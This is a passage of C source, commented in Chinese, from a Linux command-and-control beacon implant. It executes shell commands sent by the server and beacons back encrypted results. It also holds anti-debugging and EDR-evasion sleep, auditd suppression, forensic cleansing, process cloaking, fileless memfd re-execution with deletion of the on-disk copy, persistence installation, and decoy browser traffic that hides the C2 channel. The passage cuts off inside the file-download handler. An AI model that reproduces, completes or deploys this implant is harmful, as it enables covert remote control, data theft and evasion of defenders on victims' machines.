static void _rq_enqueue(const uint8_t *key, const uint8_t *result, size_t rlen);

/* ── 单调时钟（毫秒），失败返回 -1 ── */
static int64_t _mono_ms(void) {
    struct timespec ts;
    if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0) return -1;
    return (int64_t)ts.tv_sec * 1000 + (int64_t)(ts.tv_nsec / 1000000);
}

/* ── 有界缓冲区：唯一持有者，扩容失败不改动原指针 ── */
typedef struct {
    uint8_t *p;
    size_t   len;
    size_t   cap;
    size_t   limit;   /* 本任务输出上限（<= EXEC_OUT_MAX） */
} exec_buf;

static void _eb_init(exec_buf *b, size_t limit) {
    b->p = NULL; b->len = 0; b->cap = 0; b->limit = limit;
}

static void _eb_free(exec_buf *b) {
    if (b->p) free(b->p);
    b->p = NULL; b->len = 0; b->cap = 0;
}

/* 预留 extra 字节；返回 EXEC_OK / EXEC_OUT_LIMIT / EXEC_NOMEM */
static int _eb_reserve(exec_buf *b, size_t extra) {
    if (b->len > b->limit) return EXEC_ERR_IO;   /* 内部不变量被破坏 */
    if (extra > b->limit - b->len) return EXEC_OUT_LIMIT;

    size_t need = b->len + extra;
    if (need <= b->cap) return EXEC_OK;

    size_t ncap = b->cap ? b->cap : (size_t)EXEC_IO_CHUNK;
    while (ncap < need) {
        if (ncap > b->limit / 2) { ncap = b->limit; break; }
        ncap *= 2;
    }
    if (ncap > b->limit) ncap = b->limit;
    if (ncap < need) return EXEC_OUT_LIMIT;
    if (ncap > EXEC_MEM_MAX) return EXEC_NOMEM;

    uint8_t *tmp = (uint8_t*)realloc(b->p, ncap);
    if (!tmp) return EXEC_NOMEM;                  /* 原 b->p 保持有效 */
    b->p = tmp;
    b->cap = ncap;
    return EXEC_OK;
}

/* ── 内置命令的有界写入：返回 0 成功，-1 表示放不下（已截断） ── */
static int _bput(char *out, size_t osz, size_t *off, const char *fmt, ...) {
    if (!out || !off || osz == 0 || *off >= osz) return -1;
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(out + *off, osz - *off, fmt, ap);
    va_end(ap);
    if (n < 0) return -1;
    if ((size_t)n >= osz - *off) { *off = osz - 1; out[*off] = 0; return -1; }
    *off += (size_t)n;
    return 0;
}

/* ── 内置命令：1=已处理, 0=不是内置命令, -1=已处理但输出被截断 ── */
static int _builtin(const char *cmd, char *out, size_t osz, int *truncated) {
    size_t off = 0;
    if (truncated) *truncated = 0;
    if (!cmd || !out || osz == 0) return 0;
    out[0] = 0;

    /* ps */
    if (strncmp(cmd, "ps", 2) == 0 && (cmd[2] == 0 || cmd[2] == ' ')) {
        DIR *d = opendir("/proc");
        if (!d) return 0;                       /* 交给外部 ps */
        struct dirent *e;
        int cut = 0;
        while ((e = readdir(d)) != NULL) {
            int pid = atoi(e->d_name);
            if (pid <= 0) continue;
            if (off + 256 >= osz) { cut = 1; break; }
            char lb[128];
            snprintf(lb, sizeof(lb), "/proc/%d/cmdline", pid);
            FILE *f = fopen(lb, "r");
            char pn[128];
            memset(pn, 0, sizeof(pn));
            if (f) {
                int rn = (int)fread(pn, 1, sizeof(pn) - 1, f);
                fclose(f);
                if (rn < 0) rn = 0;
                for (int ii = 0; ii < rn; ii++) if (!pn[ii]) pn[ii] = ' ';
                pn[rn] = 0;
            }
            if (_bput(out, osz, &off, "%6d %s\n", pid, pn[0] ? pn : "[kernel]") < 0) {
                cut = 1; break;
            }
        }
        closedir(d);
        if (cut) { if (truncated) *truncated = 1; return -1; }
        return 1;
    }

    /* ls */
    if (strncmp(cmd, "ls", 2) == 0 && (cmd[2] == 0 || cmd[2] == ' ')) {
        const char *path = cmd[2] ? cmd + 3 : ".";
        DIR *d = opendir(path);
        if (!d) {
            if (_bput(out, osz, &off, "ls: %s", strerror(errno)) < 0) {
                if (truncated) *truncated = 1;
                return -1;
            }
            return 1;
        }
        struct dirent *e;
        int cut = 0;
        while ((e = readdir(d)) != NULL) {
            if (off + 256 >= osz) { cut = 1; break; }
            if (_bput(out, osz, &off, "%s\n", e->d_name) < 0) { cut = 1; break; }
        }
        closedir(d);
        if (cut) { if (truncated) *truncated = 1; return -1; }
        return 1;
    }

    /* cat */
    if (strncmp(cmd, "cat", 3) == 0 && (cmd[3] == 0 || cmd[3] == ' ')) {
        const char *path = cmd[4] ? cmd + 4 : NULL;
        if (!path) {
            if (_bput(out, osz, &off, "cat: <path>") < 0) {
                if (truncated) *truncated = 1;
                return -1;
            }
            return 1;
        }
        FILE *f = fopen(path, "r");
        if (!f) {
            if (_bput(out, osz, &off, "cat: %s", strerror(errno)) < 0) {
                if (truncated) *truncated = 1;
                return -1;
            }
            return 1;
        }
        int cut = 0;
        char lb[512];
        for (;;) {
            if (off + 512 >= osz) {             /* 空间不足: 探测是否还有数据 */
                if (fgets(lb, sizeof(lb), f)) cut = 1;
                break;
            }
            if (!fgets(lb, sizeof(lb), f)) break;
            if (_bput(out, osz, &off, "%s", lb) < 0) { cut = 1; break; }
        }
        fclose(f);
        if (cut) { if (truncated) *truncated = 1; return -1; }
        return 1;
    }

    /* netstat */
    if (strncmp(cmd, "netstat", 7) == 0) {
        FILE *f = fopen("/proc/net/tcp", "r");
        if (!f) return 0;
        char lb[256];
        int cut = 0;
        if (fgets(lb, sizeof(lb), f)) {
            while (fgets(lb, sizeof(lb), f)) {
                if (off + 128 >= osz) { cut = 1; break; }
                unsigned la = 0, ra = 0;
                int lp = 0, rp = 0, st = 0;
                if (sscanf(lb, "%*d: %8x:%4x %8x:%4x %2x",
                           &la, &lp, &ra, &rp, &st) != 5) continue;
                char ls[64], rs[64];
                snprintf(ls, sizeof(ls), "%u.%u.%u.%u:%d",
                         la & 0xFF, (la >> 8) & 0xFF, (la >> 16) & 0xFF, (la >> 24) & 0xFF, lp);
                snprintf(rs, sizeof(rs), "%u.%u.%u.%u:%d",
                         ra & 0xFF, (ra >> 8) & 0xFF, (ra >> 16) & 0xFF, (ra >> 24) & 0xFF, rp);
                static const char *ss[] = {"ERR","ESTABLISHED","SYN_SENT","SYN_RECV",
                    "FIN_W1","FIN_W2","TIME_WAIT","CLOSED","CLOSE_WAIT",
                    "LAST_ACK","LISTEN","CLOSING"};
                int si = (st >= 0 && st < 12) ? st : 0;
                if (_bput(out, osz, &off, "%s -> %s %s\n", ls, rs, ss[si]) < 0) {
                    cut = 1; break;
                }
            }
        }
        fclose(f);
        if (cut) { if (truncated) *truncated = 1; return -1; }
        return 1;
    }

    return 0; /* 不是内置命令 */
}

/* ── 子进程执行：超时 + 输出上限 + 进程组清理 ── */
static int _exec_run(const char *cmd, uint8_t **out, size_t *out_len, int *child_status)
{
    /* 1. 入口立即初始化输出参数，绝不沿用调用方旧值 */
    if (out) *out = NULL;
    if (out_len) *out_len = 0;
    if (child_status) *child_status = 0;
    if (!out || !out_len) return EXEC_ERR_ARG;
    if (!cmd || !cmd[0]) return EXEC_ERR_ARG;

    /* 2. 内置命令：写入栈上有界缓冲，成功后才分配结果
     *    注: 内置路径的栈缓冲最大 64 KiB，大于该值的输出按上限处理
     *    （EXEC_OUT_MAX 更小时以 EXEC_OUT_MAX 为准）。 */
    {
        char bbuf[65536];
        size_t bcap = sizeof(bbuf);
        if ((size_t)EXEC_OUT_MAX + 1 < bcap) bcap = (size_t)EXEC_OUT_MAX + 1;
        int trunc = 0;
        int br = _builtin(cmd, bbuf, bcap, &trunc);
        if (br != 0) {
            if (trunc) return EXEC_OUT_LIMIT;
            size_t blen = strnlen(bbuf, bcap - 1);
            if (blen == 0) return EXEC_OK;              /* 成功但无输出 → NULL/0 */
            if (blen > (size_t)EXEC_OUT_MAX) return EXEC_OUT_LIMIT;
            if (blen > (size_t)EXEC_MEM_MAX) return EXEC_NOMEM;
            uint8_t *p = (uint8_t*)malloc(blen + 1);
            if (!p) return EXEC_NOMEM;
            memcpy(p, bbuf, blen + 1);
            *out = p;
            *out_len = blen;
            return EXEC_OK;
        }
    }

    /* 3. 管道 + fork：子进程独立进程组，便于整组终止 */
    int pfd[2] = {-1, -1};
    if (pipe2(pfd, O_CLOEXEC) != 0) return EXEC_ERR_SPAWN;

    pid_t pid = fork();
    if (pid < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return EXEC_ERR_SPAWN;
    }

    if (pid == 0) {
        setpgid(0, 0);
        close(pfd[0]);
        if (dup2(pfd[1], STDOUT_FILENO) < 0 ||
            dup2(pfd[1], STDERR_FILENO) < 0) _exit(126);
        if (pfd[1] > STDERR_FILENO) close(pfd[1]);
        signal(SIGPIPE, SIG_DFL);
        {
            struct rlimit rl;
            rl.rlim_cur = rl.rlim_max = (rlim_t)EXEC_CHILD_CPU_SEC;
            (void)setrlimit(RLIMIT_CPU, &rl);
            rl.rlim_cur = rl.rlim_max = (rlim_t)EXEC_CHILD_AS_MB * 1024u * 1024u;
            (void)setrlimit(RLIMIT_AS, &rl);
        }
        /* 不把 beacon 的套接字/文件描述符泄漏给命令进程 */
        {
#ifdef SYS_close_range
            if (syscall(SYS_close_range, 3U, ~0U, 0U) != 0)
#endif
            {
                long mf = sysconf(_SC_OPEN_MAX);
                if (mf < 0 || mf > 65536) mf = 65536;
                for (int i = 3; i < (int)mf; i++) close(i);
            }
        }
        execl("/bin/sh", "sh", "-c", cmd, (char*)NULL);
        _exit(127);
    }

    /* 父进程：与子进程竞争的 setpgid 另一半 */
    (void)setpgid(pid, pid);
    close(pfd[1]);
    pfd[1] = -1;

    int status = EXEC_OK;
    int64_t deadline = _mono_ms();
    if (deadline > 0) deadline += EXEC_DEADLINE_MS;
    else status = EXEC_ERR_IO;

    exec_buf b;
    _eb_init(&b, (size_t)EXEC_OUT_MAX);

    while (status == EXEC_OK) {
        if (!g_run) { status = EXEC_CANCEL; break; }         /* 取消请求 */
        int64_t now = _mono_ms();
        if (now < 0) { status = EXEC_ERR_IO; break; }
        if (now >= deadline) { status = EXEC_TIMEOUT; break; }

        int wait_ms = (int)(deadline - now);
        if (wait_ms > EXEC_POLL_MS) wait_ms = EXEC_POLL_MS;

        struct pollfd pv;
        pv.fd = pfd[0];
        pv.events = POLLIN;
        pv.revents = 0;
        int pr = poll(&pv, 1, wait_ms);
        if (pr < 0) {
            if (errno == EINTR) continue;
            status = EXEC_ERR_IO;
            break;
        }
        if (pr == 0) continue;                               /* 期限/取消在下一轮检查 */

        if (pv.revents & (POLLIN | POLLHUP | POLLERR)) {
            uint8_t chunk[EXEC_IO_CHUNK];
            ssize_t n = read(pfd[0], chunk, sizeof(chunk));
            if (n < 0) {
                if (errno == EINTR) continue;
                status = EXEC_ERR_IO;
                break;
            }
            if (n == 0) break;                               /* EOF */
            size_t un = (size_t)n;
            if (un > (size_t)EXEC_OUT_MAX - b.len) {         /* 先做上限检查 */
                status = EXEC_OUT_LIMIT;
                break;
            }
            int rv = _eb_reserve(&b, un);
            if (rv != EXEC_OK) { status = rv; break; }
            memcpy(b.p + b.len, chunk, un);
            b.len += un;
        }
    }

    if (pfd[0] >= 0) { close(pfd[0]); pfd[0] = -1; }

    /* 4. 失败/超限：终止整个进程组，避免派生进程继续占用管道 */
    if (status != EXEC_OK) {
        if (kill(-pid, SIGKILL) != 0) (void)kill(pid, SIGKILL);
    }

    /* 5. 回收：期限取「总期限」与「回收期限」的较小值 */
    int ws = 0;
    int reaped = 0;
    int64_t now0 = _mono_ms();
    int64_t reap_deadline = (now0 > 0) ? now0 + EXEC_REAP_MS : -1;
    if (reap_deadline > 0 && deadline > 0 && reap_deadline > deadline)
        reap_deadline = deadline;

    for (;;) {
        pid_t wr = waitpid(pid, &ws, WNOHANG);
        if (wr == pid) { reaped = 1; break; }
        if (wr < 0) {
            if (errno == EINTR) continue;
            if (errno == ECHILD) { reaped = 1; ws = 0; break; } /* 已被外部回收 */
            status = EXEC_ERR_CLEANUP;
            break;
        }
        int64_t now = _mono_ms();
        if (now < 0) { status = EXEC_ERR_CLEANUP; break; }
        if (reap_deadline > 0 && now >= reap_deadline) {
            status = (deadline > 0 && now >= deadline) ? EXEC_TIMEOUT : EXEC_ERR_CLEANUP;
            break;
        }
        usleep(5000);
    }

    /* 未回收成功：再杀一次并做最后一次非阻塞回收 */
    if (!reaped) {
        (void)kill(-pid, SIGKILL);
        (void)kill(pid, SIGKILL);
        if (waitpid(pid, &ws, WNOHANG) == pid) reaped = 1;
    }
    if (child_status && reaped) *child_status = ws;

    /* 6. 统一清理 / 所有权转交 */
    if (status != EXEC_OK) {
        _eb_free(&b);
        *out = NULL;
        *out_len = 0;
        return status;
    }
    if (b.len == 0) {
        _eb_free(&b);
        return EXEC_OK;                       /* 成功但无输出：NULL + 0 */
    }
    *out = b.p;                               /* 所有权转交 */
    *out_len = b.len;
    return EXEC_OK;
}

/* ── 异步提交：把任务从控制消息循环中隔离出去 ── */
typedef struct {
    char    cmd[EXEC_CMD_MAX];
    uint8_t key[CC_KEY];
} exec_job;

static void _exec_slot_release(void) {
    pthread_mutex_lock(&g_exec_lock);
    if (g_exec_active > 0) g_exec_active--;
    pthread_mutex_unlock(&g_exec_lock);
}

static void _exec_report(const uint8_t *key, int st) {
    char msg[128];
    int n = snprintf(msg, sizeof(msg), "[exec %s]\n", _exec_status_str(st));
    if (n > 0) _rq_enqueue(key, (const uint8_t*)msg, (size_t)n);
}

static void *_exec_worker(void *arg) {
    exec_job *job = (exec_job*)arg;
    uint8_t *res = NULL;
    size_t res_len = 0;
    int cst = 0;

    int st = _exec_run(job->cmd, &res, &res_len, &cst);
    if (st == EXEC_OK) {
        if (res && res_len > 0) _rq_enqueue(job->key, res, res_len);
    } else {
        _exec_report(job->key, st);
    }
    free(res);                                /* NULL 也安全 */
    _exec_slot_release();
    free(job);
    return NULL;
}

/* 返回 EXEC_OK 表示已提交；其他状态由调用方上报 */
static int _exec_submit(const char *cmd, const uint8_t *key) {
    if (!cmd || !cmd[0]) return EXEC_ERR_ARG;
    size_t cl = strlen(cmd);
    if (cl >= (size_t)EXEC_CMD_MAX) return EXEC_TOO_LONG;

    pthread_mutex_lock(&g_exec_lock);
    if (g_exec_active >= EXEC_MAX_CONCURRENT) {
        pthread_mutex_unlock(&g_exec_lock);
        return EXEC_BUSY;
    }
    g_exec_active++;
    pthread_mutex_unlock(&g_exec_lock);

    exec_job *job = (exec_job*)malloc(sizeof(*job));
    if (!job) { _exec_slot_release(); return EXEC_NOMEM; }
    memcpy(job->cmd, cmd, cl + 1);
    if (key) memcpy(job->key, key, CC_KEY);
    else memset(job->key, 0, CC_KEY);

    pthread_t th;
    pthread_attr_t at;
    if (pthread_attr_init(&at) != 0) {
        free(job); _exec_slot_release(); return EXEC_ERR_SPAWN;
    }
    (void)pthread_attr_setdetachstate(&at, PTHREAD_CREATE_DETACHED);
    int rc = pthread_create(&th, &at, _exec_worker, job);
    pthread_attr_destroy(&at);
    if (rc != 0) {
        free(job);
        _exec_slot_release();
        return EXEC_ERR_SPAWN;
    }
    return EXEC_OK;
}

/* ═══════════════════════════════════════════════════════
 * §13 协议消息
 * ═══════════════════════════════════════════════════════ */
enum {
    MSG_NOOP     = 0x00,
    MSG_EXEC     = 0x10,
    MSG_RESULT   = 0x11,
    MSG_SLEEP    = 0x30,
    MSG_FILE_DL  = 0x40,  /* 下载文件 */
    MSG_FILE_UL  = 0x41,  /* 上传文件 */
    MSG_FILE_DAT = 0x42,  /* 文件数据块 */
    MSG_SCREEN   = 0x50,  /* 截图请求 */
    MSG_SOCKS    = 0x60,  /* SOCKS5 代理数据 */
    MSG_MODULE   = 0x70,  /* 动态模块加载 */
    MSG_EXIT     = 0xFF,
};

/* ── 结果队列: 执行命令后加密排队，下次请求时发送 ──
 * 工作线程与主循环并发访问，必须加锁；入队同时受内存预算约束，
 * 避免输出上限内的结果在加密/base64/封装阶段再次放大到无界。 */
#define RQ_MAX 2
static struct {
    uint8_t *data;
    size_t   len;
    int      count;
} g_rq = {NULL, 0, 0};
static pthread_mutex_t g_rq_lock = PTHREAD_MUTEX_INITIALIZER;

static void _rq_enqueue_locked(const uint8_t *key, const uint8_t *result, size_t rlen) {
    if (g_rq.count >= RQ_MAX || !result || rlen == 0) return;
    if (rlen > SIZE_MAX - CC_NONCE - POLY_TAG - 64) return;  /* 加法溢出检查 */
    size_t blk = rlen + POLY_TAG;
    if ((size_t)CC_NONCE + blk > (size_t)EXEC_RQ_MEM_MAX) return;  /* 封装预算 */

    /* 内层加密: nonce(12) + ct + tag(16) */
    uint8_t nonce[CC_NONCE];
    _rand_bytes(nonce, CC_NONCE);
    uint8_t *enc = (uint8_t*)malloc((size_t)CC_NONCE + blk);
    if (!enc) return;
    memcpy(enc, nonce, CC_NONCE);
    if (_aead_enc(key, nonce, (const uint8_t*)"c2/v3", 5,
                   result, rlen, enc + CC_NONCE, enc + CC_NONCE + rlen) < 0) {
        free(enc); return;
    }
    /* base64 → 拼 MSG_RESULT 明文消息 "11\ndata=<b64>\n\n" */
    char *b64 = _b64enc(enc, (size_t)CC_NONCE + blk);
    free(enc);
    if (!b64) return;

    size_t bl = strlen(b64);
    if (bl > (size_t)EXEC_RQ_MEM_MAX || bl > SIZE_MAX - 64) { free(b64); return; }
    size_t msg_cap = bl + 32;
    uint8_t *msg = (uint8_t*)malloc(msg_cap);
    if (!msg) { free(b64); return; }
    int ml = snprintf((char*)msg, msg_cap, "%.2X\ndata=%s\n\n", MSG_RESULT, b64);
    free(b64);
    if (ml < 0 || (size_t)ml >= msg_cap) { free(msg); return; }
    free(g_rq.data);
    g_rq.data = msg;   /* 存明文消息, 外层加密交给 _build_request */
    g_rq.len  = (size_t)ml;
    g_rq.count++;
}

static void _rq_enqueue(const uint8_t *key, const uint8_t *result, size_t rlen) {
    pthread_mutex_lock(&g_rq_lock);
    _rq_enqueue_locked(key, result, rlen);
    pthread_mutex_unlock(&g_rq_lock);
}

/* 取排队结果并清空队列 */
static uint8_t *_rq_dequeue(size_t *out_len) {
    if (!out_len) return NULL;
    *out_len = 0;
    pthread_mutex_lock(&g_rq_lock);
    uint8_t *r = NULL;
    if (g_rq.count > 0 && g_rq.data) {
        r = g_rq.data;
        *out_len = g_rq.len;
        g_rq.data = NULL; g_rq.len = 0; g_rq.count = 0;
    }
    pthread_mutex_unlock(&g_rq_lock);
    return r;
}

/* 将已构造好的明文消息放回队列（发送失败时调用，避免结果永久丢失） */
static void _rq_requeue(uint8_t *data, size_t len) {
    if (!data || len == 0) { free(data); return; }
    pthread_mutex_lock(&g_rq_lock);
    free(g_rq.data);
    g_rq.data = data;
    g_rq.len = len;
    g_rq.count = 1;
    pthread_mutex_unlock(&g_rq_lock);
}

/* 消息格式: hex_type\nkey=val\nkey=val\n\n */
static int _msg_parse(const uint8_t *d, size_t n, uint8_t *type, char **kv) {
    if (n < 3) return -1;
    char tmp[3] = {(char)d[0], (char)d[1], 0};
    *type = (uint8_t)strtol(tmp, NULL, 16);
    const char *body = NULL;
    for (size_t i = 0; i < n; i++) { if (d[i]=='\n') { body=(const char*)d+i+1; break; } }
    if (!body) return -1;
    const char *ke = strstr(body, "\n\n");
    size_t kl = ke ? (size_t)(ke-body) : (n - (size_t)(body-(const char*)d));
    *kv = (char*)malloc(kl+1);
    if (!*kv) return -1;
    memcpy(*kv, body, kl); (*kv)[kl]=0;
    return 0;
}

static char *_kv_get(const char *kv, const char *key) {
    size_t kl = strlen(key);
    const char *p = kv;
    while (*p) {
        if (strncmp(p, key, kl)==0 && p[kl]=='=') {
            const char *st = p+kl+1, *ed = strchr(st,'\n');
            size_t vl = ed ? (size_t)(ed-st) : strlen(st);
            char *v = (char*)malloc(vl+1);
            if (v) { memcpy(v, st, vl); v[vl]=0; }
            return v;
        }
        p = strchr(p,'\n'); if (!p) break; p++;
    }
    return NULL;
}

/* ═══════════════════════════════════════════════════════
 * §14 主入口
 * ═══════════════════════════════════════════════════════ */

static volatile int g_run = 1;
static int g_lp = LP_MIN;  /* 当前长轮询间隔 */

static void _on_sig(int s) { (void)s; g_run = 0; }

/* ── Sleep 混淆: 分段微睡眠 + 定期 tracer 检查 ──
 * 对抗 EDR 休眠期内存扫描:
 *   1. 不长时间连续 sleep → 将长 sleep 分割为 1s 段
 *   2. 每段醒来检查 TracerPid → 被 attach 则立即退出
 *   3. 使用 usleep + 随机微调 → 无固定周期特征
 *   4. 避免使用 sleep() → 信号中断安全 */
static void _stealth_sleep(unsigned total_sec) {
    if (total_sec == 0) return;
    for (unsigned elapsed = 0; elapsed < total_sec && g_run; elapsed++) {
        /* 检查是否被调试 (利用已有的 TracerPid 检测) */
        FILE *fp = fopen(_S(0xB0), "r");
        if (fp) {
            char line[128];
            while (fgets(line, sizeof(line), fp)) {
                if (strncmp(line, _S(0xB1), 10) == 0) {
                    if (atoi(line + 10) != 0) { fclose(fp); _exit(1); }
                    break;
                }
            }
            fclose(fp);
        }
        /* 1 秒分段, 加 0-200ms 随机抖动 */
        usleep((useconds_t)(1000000 + (rand() % 200000)));
    }
}

/* ── Sleep 混淆 (毫秒版) ── */
static void _stealth_usleep(useconds_t usec) {
    if (usec == 0) return;
    /* 每 500ms 检查一次 tracer */
    while (usec > 500000 && g_run) {
        FILE *fp = fopen(_S(0xB0), "r");
        if (fp) {
            char line[128]; int traced = 0;
            while (fgets(line, sizeof(line), fp)) {
                if (strncmp(line, _S(0xB1), 10) == 0) {
                    if (atoi(line + 10) != 0) traced = 1;
                    break;
                }
            }
            fclose(fp);
            if (traced) _exit(1);
        }
        usleep(500000);
        usec -= 500000;
    }
    if (usec > 0 && g_run) usleep(usec);
}

/* 诊断日志: 落盘 /tmp/beacon.log (stdio 被重定向到 /dev/null, 只能落盘) */
static void _dbg(const char *fmt, ...) {
    FILE *f = fopen("/tmp/beacon.log", "a");
    if (!f) return;
    va_list ap; va_start(ap, fmt);
    vfprintf(f, fmt, ap); va_end(ap);
    fputc('\n', f);
    fclose(f);
}

int main(int argc, char **argv) {
    /* ── A. 最早阶段: 反调试检测 ── */
    _dbg("main start, argc=%d", argc);
    int anti = _anti_debug();
    _dbg("anti_debug score=%d", anti);
    _sandbox_stall(anti);

    /* ── A2. auditd 抑制 ── */
    _suppress_auditd();

    /* ── B. 禁止 core dump + 历史清理 ── */
    signal(SIGPIPE, SIG_IGN);
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, _on_sig);
    signal(SIGINT, _on_sig);
    /* SIGCHLD 保持默认: 执行模块需要 waitpid 拿到退出状态并回收
     * 自己 fork 的进程。若设为 SIG_IGN, 子进程被自动回收,
     * waitpid 返回 ECHILD, 无法区分正常退出与超时清理。 */

    _forensic_cleanse();

    /* ── C. 随机种子 ── */
    {
        uint32_t seed;
        int fd = open(_S(0x02), O_RDONLY);
        if (fd >= 0) { read(fd, &seed, sizeof(seed)); close(fd); }
        else seed = (uint32_t)(time(NULL) ^ getpid());
        srand((unsigned)seed);
    }

    /* ── D. 守护化 + 进程伪装 ── */
#ifndef DEBUG
    {
        pid_t pid = fork();
        if (pid < 0) return 1;
        if (pid > 0) return 0; /* 父退出 */
        setsid();
        int dn = open(_S(0x01), O_RDWR);
        if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
        chdir("/");
    }
#endif
    _process_cloak(argc, argv);

    /* ── E. memfd_create 无盘执行 (如果可能) ── */
#ifdef PLAT_LINUX
    {
        /* 检查是否已经在 memfd 中运行 (避免无限递归) */
        char exe_path[512];
        ssize_t xl = readlink(_S(0x03), exe_path, sizeof(exe_path)-1);
        if (xl > 0) {
            exe_path[xl] = 0;
            if (!strstr(exe_path, "memfd") && !strstr(exe_path, " deleted")) {
                /* 在磁盘上 → 迁移到 memfd */
                if (_memfd_exec() == 0) return 0;
                /* 失败 → 继续执行 (可能内核太旧) */
            }
        }

        /* memfd 迁移成功后, 新进程携带 SELF_ORIG 环境变量进来。
         * 此处删除原磁盘样本 (无盘化完成), 并清除环境变量 */
        const char *orig = getenv("SELF_ORIG");
        if (orig && orig[0]) {
            unlink(orig);
            unsetenv("SELF_ORIG");
        }
    }
#endif

    /* ── F. 持久化安装 ── */
    _persist_install();

    /* ── G. 密钥派生 ── */
    uint8_t sk[CC_KEY];
    {
        char hn[256] = "unknown";
        gethostname(hn, sizeof(hn));
        /* 显式盐优先（-DSALT_HOST），否则回退 hostname —— 与 3c_server.py --salt 对应 */
        const char *salt_src = SALT_HOST[0] ? SALT_HOST : hn;
        uint8_t salt[SH256_DL];
        sh256_ctx sc;
        _sh_init(&sc); _sh_up(&sc, (const uint8_t*)salt_src, strlen(salt_src));
        _sh_up(&sc, (const uint8_t*)SNI_HOST, strlen(SNI_HOST));
        _sh_fi(&sc, salt);
        _derive_key(KEY_SEED, salt, SH256_DL, sk);
        {
            char skhex[65]; for (int _i = 0; _i < 16; _i++) sprintf(skhex + _i*2, "%02x", sk[_i]);
            skhex[32] = 0;
            _dbg("KDF: salt=%s sni=%s sk16=%s", salt_src, SNI_HOST, skhex);
        }
    }

    /* ── H. HTTP 伪装参数预热 ── */
    _ua_pool_init();

    /* ── I. 主循环: 长轮询 + 浏览器链 ── */
    int consec_fail = 0;
    void *tls = NULL;
    sock_t fd = SOCK_INV;
    int fresh_conn = 1; /* 新连接需要模拟浏览会话 */

    while (g_run) {
        /* ── 连接管理: keep-alive 检测 ── */
        if (fd != SOCK_INV && !_conn_alive(fd, tls)) {
            if (tls) { _tls_disconnect(tls); tls = NULL; }
            sc_close(fd); fd = SOCK_INV;
        }

        /* 建立连接 */
        if (fd == SOCK_INV) {
            fd = _cdn_connect_full(&tls);
            if (fd == SOCK_INV) {
                /* HTTP(S) 失败 → 退避重试 */
                consec_fail++;
                int bo = 1 << (consec_fail > 10 ? 10 : consec_fail);
                if (bo > 3600) bo = 3600;
                int jit = (rand() % (bo*3/5)) - (bo*3/10);
                int wait = bo + jit;
                if (wait < 10) wait = 10;

                _stealth_sleep((unsigned)wait);
                continue;
            }
            consec_fail = 0;
            fresh_conn = 1; /* 新连接 → 需要浏览器前导链 */
        }

        /* ── 浏览器会话模拟: 新连接先发诱饵请求 ── */
        /* 流量分析看到: GET / → GET /assets/main.js → POST /api/v1/events */
        /* 单个 C2 请求淹没在正常浏览行为中 */
        if (fresh_conn) {
            _browse_sim(tls, fd, 1); /* pre=1: 前导浏览链 */
            fresh_conn = 0;
        }

        /* ── C2 请求 (看起来像浏览会话中的又一个 API 调用) ── */
        const char *ua = _ua_pool[rand() % UA_POOL_SIZE];
        const char *method = (rand() % 10 == 0) ? "POST" : "GET";

        /* 构建请求 body: 优先发送排队结果, 否则发 NOOP */
        uint8_t *req_body = NULL; size_t req_body_len = 0;
        uint8_t *queued = _rq_dequeue(&req_body_len);
        int is_queued = (queued != NULL);
        if (queued) {
            req_body = queued;
        } else {
            req_body = (uint8_t*)malloc(64);
            req_body_len = (size_t)snprintf((char*)req_body, 64, "%.2X\n\n", MSG_NOOP);
        }

        int lp_to = g_lp + (rand() % (g_lp/5)) - (g_lp/10);
        if (lp_to < 30) lp_to = 30;

        /* ── 自适应 Jitter: 根据系统负载调整间隔 ── */
        /* 负载高 → 延长 sleep (模拟自然节流, 不像定时 beacon) */
        {
            double load = 0.0;
            FILE *lf = fopen("/proc/loadavg", "r");
            if (lf) {
                fscanf(lf, "%lf", &load);
                fclose(lf);
                int adj = (int)(load * 8); /* 负载1.0 → +8秒 */
                if (adj > 0 && adj < 600) lp_to += adj;
            }
        }

        size_t resp_len = 0;
        int req_sent = 0;
        uint8_t *resp = _http_roundtrip(
            tls, fd, method, FRONT_HOST, FRONT_PATH, ua,
            req_body, req_body_len, sk, &resp_len, lp_to, &req_sent);

        /* 请求未成功发出且 body 是排队结果 → 放回队列, 下次再发 */
        if (!resp && !req_sent && is_queued) {
            _rq_requeue(req_body, req_body_len);
            req_body = NULL; /* 队列已接管, 不再 free */
        }
        free(req_body);

        /* ── 请求后随机追加 1 个后续资源请求 ── */
        /* 模拟浏览器在 API 响应后继续加载资源 */
        if (rand() % 3 == 0) {
            _browse_sim(tls, fd, 0); /* pre=0: 后续浏览 */
        }

        if (!resp) {
            /* 响应为空: 先检查连接是否还活着 (可能是临时超时) */
            if (_conn_alive(fd, tls)) {
                /* 连接存活 → keep-alive ping → 下一轮继续用 */
                _conn_keepalive(fd, tls);
            } else {
                if (tls) { _tls_disconnect(tls); tls = NULL; }
                sc_close(fd); fd = SOCK_INV;
            }
            /* 断开后大间隔 → 不像 beacon 的精确重连 */
            _stealth_usleep((useconds_t)(500000 + rand() % 1500000));
            continue;
        }

        /* 收到响应 → 解密 + 处理 */
        /* (简化: 响应格式同请求) */
        if (resp_len > CC_NONCE + POLY_TAG) {
            uint8_t *nonce = resp;
            size_t ct_len = resp_len - CC_NONCE - POLY_TAG;
            uint8_t *ct = resp + CC_NONCE;
            uint8_t *tag = ct + ct_len;
            uint8_t *pt = (uint8_t*)malloc(ct_len + 1);
            if (pt) {
                if (_aead_dec(sk, nonce, (const uint8_t*)"c2/v3", 5,
                               ct, ct_len, tag, pt) == 0) {
                    pt[ct_len] = 0;
                    uint8_t mt; char *kv = NULL;
                    if (_msg_parse(pt, ct_len, &mt, &kv) == 0) {
                        switch (mt) {
                        case MSG_NOOP: break;
                        case MSG_EXEC: {
                            char *cmd = _kv_get(kv, "cmd");
                            if (cmd) {
                                /* 异步提交: 命令在独立线程中执行, 主循环继续处理
                                 * 控制消息与取消请求。结果由工作线程入队后下次发送。
                                 * 返回非 EXEC_OK 时仍需上报明确状态。 */
                                int sr = _exec_submit(cmd, sk);
                                if (sr != EXEC_OK) _exec_report(sk, sr);
                                free(cmd);
                            }
                            break;
                        }
                        case MSG_FILE_DL: {
                            char *path = _kv_get(kv, "path");
                            if (path) {
                                FILE *fp = fopen(path, "rb");
                                if (fp) {
                                    fseek(fp, 0, SEEK_END);
                                    long sz = ftell(fp); fseek(fp, 0, SEEK_SET);
